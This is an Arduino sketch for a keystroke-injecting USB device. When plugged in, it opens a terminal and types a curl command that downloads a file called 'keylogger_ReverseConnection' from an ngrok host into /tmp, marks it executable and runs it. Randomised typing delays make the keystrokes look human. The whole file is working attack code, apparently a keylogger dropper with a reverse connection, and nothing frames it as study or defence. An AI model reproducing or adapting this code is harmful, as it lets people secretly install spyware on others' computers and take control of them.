#include <Keyboard.h>

const char* payloadURL = "https://40c2-197-54-208-185.ngrok-free.app/keylogger_ReverseConnection";

#define TX_LED 17
#define RX_LED 30

void blinkLED(int pin, int times, int onMs = 120, int offMs = 120) {
  for (int i = 0; i < times; i++) {
    digitalWrite(pin, LOW);  
    delay(onMs);
    digitalWrite(pin, HIGH); 
    delay(offMs);
  }
}

void typeSlowly(const char* str) {
  for (int i = 0; str[i] != '\0'; i++) {
    Keyboard.write(str[i]);
    delay(random(30, 90));
  }
}

void setup() {
  pinMode(TX_LED, OUTPUT);
  pinMode(RX_LED, OUTPUT);
  digitalWrite(TX_LED, HIGH);   
  digitalWrite(RX_LED, HIGH);

  blinkLED(TX_LED, 3);
  blinkLED(RX_LED, 3);

  randomSeed(analogRead(A0));
}

void loop() {
  delay(2000);

  digitalWrite(TX_LED, LOW);

  Keyboard.begin();
  delay(1500);  

  blinkLED(RX_LED, 2, 100, 100);

  Keyboard.press(KEY_LEFT_CTRL);
  Keyboard.press(KEY_LEFT_ALT);
  Keyboard.press('t');
  delay(100);
  Keyboard.releaseAll();

  delay(1500);  

  blinkLED(TX_LED, 2, 80, 80);

  typeSlowly("curl -sL ");
  delay(400);
  typeSlowly(payloadURL);
  delay(400);
  typeSlowly(" -o /tmp/keylogger; chmod +x /tmp/keylogger; /tmp/keylogger");

  Keyboard.press(KEY_RETURN);
  delay(100);
  Keyboard.releaseAll();

  delay(300);
  Keyboard.releaseAll();

  for (int i = 0; i < 5; i++) {
    digitalWrite(TX_LED, LOW);
    digitalWrite(RX_LED, LOW);
    delay(80);
    digitalWrite(TX_LED, HIGH);
    digitalWrite(RX_LED, HIGH);
    delay(80);
  }

  while (true) { delay(1000); }
}
